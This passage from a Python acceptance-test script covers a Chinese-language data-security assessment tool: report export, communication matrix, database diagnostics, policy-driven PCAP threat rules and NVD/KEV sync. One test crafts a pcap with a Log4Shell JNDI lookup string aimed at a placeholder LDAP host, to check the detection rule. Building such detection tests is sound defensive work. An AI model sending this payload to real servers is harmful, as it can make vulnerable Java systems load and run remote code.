    from ui.report.exporter_docx import export_report_docx
    d = tempfile.mkdtemp()
    report_data = {
        "project": {"name": "测试项目", "organization": "单位",
                    "industry": "金融", "assessment_start_date": "2026-01-01",
                    "assessment_end_date": "2026-01-31",
                    "data_security_officer": "张三"},
        "risks": [{"risk_dimension": "管理", "risk_category": "制度",
                   "risk_description": "缺少制度", "risk_source": "访谈"}],
        "data_asset_structured": [{"app_system": "CRM", "database_name": "crm",
                                   "table_name": "users", "field_name": "phone",
                                   "field_description": "手机号"}],
        "interview_stats": {"total": 169, "answered": 120},
    }
    xlsx = os.path.join(d, "r.xlsx")
    export_report_xlsx(report_data, xlsx, template={"org_name": "安全服务公司"})
    from openpyxl import load_workbook
    wb = load_workbook(xlsx)
    check("Excel 报告含封面/风险/资产/统计",
          {"封面信息", "风险清单", "结构化资产", "访谈统计"} <= set(wb.sheetnames),
          str(wb.sheetnames))
    # Logo：1x1 PNG 写入 docx
    png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
    logo = os.path.join(d, "logo.png")
    open(logo, "wb").write(png)
    docx = os.path.join(d, "r.docx")
    export_report_docx(report_data, docx, template={"logo_path": logo,
                                                    "org_name": "安全服务公司"})
    from docx import Document
    doc = Document(docx)
    check("Word 封面含 Logo 图片", len(doc.inline_shapes) >= 1,
          str(len(doc.inline_shapes)))


def test_comm_matrix():
    print("[20] H 通信矩阵")
    import comm_matrix
    from database import DatabaseManager
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "m.db"))
    conn = db._get_connection()
    conn.execute("INSERT INTO projects (name, organization) VALUES ('矩阵','单位')")
    conn.commit()
    pid = conn.execute("SELECT id FROM projects").fetchone()[0]
    conn.execute("INSERT INTO evidence_findings (project_id, source_type, rule_id, "
                 "severity, title, target_text) VALUES (?, 'layerb_scan', "
                 "'LB-PORT-3306', 'medium', '端口开放', '10.0.0.5:3306')", (pid,))
    conn.execute("INSERT INTO evidence_findings (project_id, source_type, rule_id, "
                 "severity, title, target_text) VALUES (?, 'layerb_scan', "
                 "'LB-BANNER-MYSQL', 'high', 'banner', '10.0.0.5:3306')", (pid,))
    conn.execute("INSERT INTO data_asset_structured (project_id, app_system, "
                 "table_name, field_name) VALUES (?, 'CRM', 'users', 'phone')", (pid,))
    conn.commit()
    db._close_conn(conn)
    db.add_db_credential(pid, "业务库", "mysql", "10.0.0.5", 3306, "app", "", "", False)
    matrix = comm_matrix.build_matrix(db, pid)
    check("矩阵含主机与应用行", len(matrix["rows"]) >= 2, str(matrix["rows"]))
    check("关系边含服务/数据库",
          any(e["type"] == "服务端口" for e in matrix["edges"])
          and any(e["type"] == "数据库连接" for e in matrix["edges"]),
          str(matrix["edges"][:4]))
    path = os.path.join(d, "matrix.xlsx")
    comm_matrix.write_matrix_xlsx(matrix, path)
    check("通信矩阵 Excel 生成", os.path.getsize(path) > 3000)


def test_db_protection():
    print("[21] I 数据库保护诊断")
    import db_protection
    d = tempfile.mkdtemp()
    from database import DatabaseManager
    db_path = os.path.join(d, "p.db")
    DatabaseManager(db_path=db_path)
    key = os.path.join(d, "evidence.key")
    info = db_protection.diagnose(db_path, key)
    names = {c["item"] for c in info["checks"]}
    check("诊断含日志模式/密钥/备份/加密",
          {"日志模式", "证据主密钥", "SQLCipher（库级加密）", "备份时效"} <= names,
          str(names))
    check("输出建议与评分", info["recommendations"] and "/" in info["score"])


def test_policy_integration():
    print("[22] 策略生效（窗口阈值 + 规则禁用）")
    import policy_engine
    import tool_orchestrator
    import pcap_engine
    d = tempfile.mkdtemp()
    pcap = os.path.join(d, "p.pcap")
    with open(pcap, "wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i in range(4):
            pkt = _eth_ip_tcp(b"", dst="10.0.0.9", seq=1 + i)
            pkt = pkt[:36] + struct.pack("!H", 2000 + i) + pkt[38:]
            fh.write(struct.pack("<IIII", int(time.time()) + i, 0, len(pkt), len(pkt)))
            fh.write(pkt)
        payload = b"GET /q=${jndi:ldap://x/a} HTTP/1.1\r\nHost: a\r\n\r\n"
        pkt = _eth_ip_tcp(payload)
        fh.write(struct.pack("<IIII", int(time.time()) + 9, 0, len(pkt), len(pkt)))
        fh.write(pkt)

    policy = {"name": "策略A", "pcap": {"max_packets": 5000},
              "threat": {"windows": {"port_scan_distinct_ports": 3},
                         "disabled_rules": ["IDS-LOG4J"]}}
    spec = {"authorization": "A", "operator": "t", "policy": policy,
            "tasks": [{"tool": "pcap", "files": [pcap]}]}
    bundle = tool_orchestrator.run_task(spec, output_dir=os.path.join(d, "out"))
    ids = {f["rule_id"] for f in bundle["results"][0]["findings"]}
    check("策略窗口阈值生效（≥3 端口即命中）",
          "PCAP-IDS-WIN-PORTSCAN" in ids, str(ids))
    check("策略禁用规则生效（无 Log4j）",
          "PCAP-IDS-LOG4J" not in ids, str(ids))

    task = policy_engine.apply_to_task({}, policy, "pcap")
    check("apply_to_task 带出窗口与禁用项",
          task.get("max_packets") == 5000
          and policy_engine.threat_config(policy)["port_scan_distinct_ports"] == 3
          and "IDS-LOG4J" in policy_engine.disabled_threat_rules(policy))


def test_vuln_update_and_components():
    print("[23] 漏洞库更新 / 组件与规则包")
    import nvd_engine
    import nvd_sync
    from database import DatabaseManager
    import component_registry

    sample = {
        "cve": {
            "id": "CVE-2099-0001",
            "descriptions": [{"lang": "en", "value": "test vuln"}],
            "published": "2026-01-01T00:00:00.000",
            "lastModified": "2026-01-02T00:00:00.000",
            "metrics": {"cvssMetricV31": [{"cvssData": {"baseScore": 7.5}}]},
            "configurations": [{"nodes": [{"cpeMatch": [{
                "criteria": "cpe:2.3:a:nginx:nginx:1.20.0:*:*:*:*:*:*:*",
                "versionStartIncluding": "1.18.0",
                "versionEndExcluding": "1.22.0"}]}]}],
            "references": [{"url": "https://example.com"}],
        }
    }
    row = nvd_engine._row_from_2_0(sample["cve"])
    check("NVD 2.0 解析 cpes（criteria）",
          "cpe:2.3:a:nginx:nginx" in (row.get("cpes") or ""), row.get("cpes"))
    check("NVD 2.0 解析版本区间",
          "1.18.0" in (row.get("version_ranges") or "")
          and "1.22.0" in row.get("version_ranges"), row.get("version_ranges"))

    # 同步（mock _fetch）
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "nvd.db"))
    orig_fetch = nvd_sync._fetch
    nvd_sync._fetch = lambda *a, **k: {"totalResults": 1,
                                      "vulnerabilities": [sample]}
    try:
        stats = nvd_sync.sync_products(
            db, [{"label": "nginx", "cpe": "cpe:2.3:a:nginx:nginx"}],
            limit_per_product=1, page_size=200, delay=0)
    finally:
        nvd_sync._fetch = orig_fetch
    check("在线同步写入 CVE", db.count_nvd_cves() == 1 and stats[0]["inserted"] == 1,
          str(stats))
    rows = db.get_all_nvd_cves()
    check("写入含 CPE 与版本区间",
          "nginx" in (rows[0].get("cpes") or ""), rows[0].get("cpes"))
    hits = nvd_engine.query_cpe_match(rows, "nginx", "1.20.0")
    check("CPE 区间匹配命中", len(hits) == 1)

    # 重复同步走 upsert（描述更新）
    sample2 = json.loads(json.dumps(sample))
    sample2["cve"]["descriptions"][0]["value"] = "updated desc"
    nvd_sync._fetch = lambda *a, **k: {"totalResults": 1,
                                      "vulnerabilities": [sample2]}
    try:
        nvd_sync.sync_products(db, [{"label": "nginx", "cpe": "cpe:2.3:a:nginx:nginx"}],
                               limit_per_product=1, page_size=200, delay=0)
    finally:
        nvd_sync._fetch = orig_fetch
    check("重复同步更新描述（upsert）",
          "updated" in (db.get_all_nvd_cves()[0].get("description") or ""))

    # KEV
    kev = os.path.join(d, "kev.json")
    with io.open(kev, "w", encoding="utf-8") as fh:
        json.dump({"vulnerabilities": [
            {"cveID": "CVE-2099-0001", "dateAdded": "2026-01-03"},
            {"cveID": "CVE-2099-9999", "dateAdded": "2026-01-04"}]}, fh)
    info = nvd_sync.import_kev(db, kev)
    check("KEV 导入与占位", info["marked"] == 2 and db.count_nvd_cves() == 2,
          str(info))

    # 组件与规则包
    comps = component_registry.list_components()
    names = {c["name"] for c in comps}
    check("组件中心含新引擎",
          {"威胁检测引擎", "接口资产画像", "规则包签名", "取证包"} <= names,
          str(sorted(names)))
    rs = component_registry.rule_set_rows()
    check("规则集清单含版本 1.1.0",
          rs and any(r["version"] == "1.1.0" for r in rs), str(len(rs)))
    tw = os.path.join("rules", "threat_windows.json")
    check("威胁窗口阈值文件存在", os.path.isfile(tw))
    pkg = os.path.join("release", "rulepacks", "dsra-rules-1.1.0.zip")
    if os.path.isfile(pkg):
        import rule_package
        info2 = rule_package.verify_package(
            pkg, os.path.join("rules", "rulepack_public.pem"))
        check("发布规则包验签", info2["ok"], str(info2["errors"]))
    else:
        NOTES_EXTRA.append("未发现发布规则包，跳过验签")


def main():
    print("=" * 62)
    print("技术核查工具独立运行能力验收（P0/P1/P2）")
    print("=" * 62)
    test_runtime_exports()
    test_credentials_and_batch()
    test_weak_lock_protection()
    test_pcap_enhanced()
    test_api_batch_and_headers()
    test_outbound_adapters()
    test_backup_deep()
    test_orchestrator_bundle()
    test_cli_end_to_end()
    test_discovery_linkage()
    test_project_mode_merges()
    test_api_inventory_persistence()
    test_threat_engine()
    test_api_profile()
    test_whitelist_validity()
    test_snapshot_records()
    test_rulepack_and_policy()
    test_evidence_package()
    test_report_xlsx_and_logo()
    test_comm_matrix()
    test_db_protection()
    test_policy_integration()
    test_vuln_update_and_components()
    print("-" * 62)
    print(f"结果: {PASS} 通过 / {FAIL} 失败")
    return 0 if FAIL == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
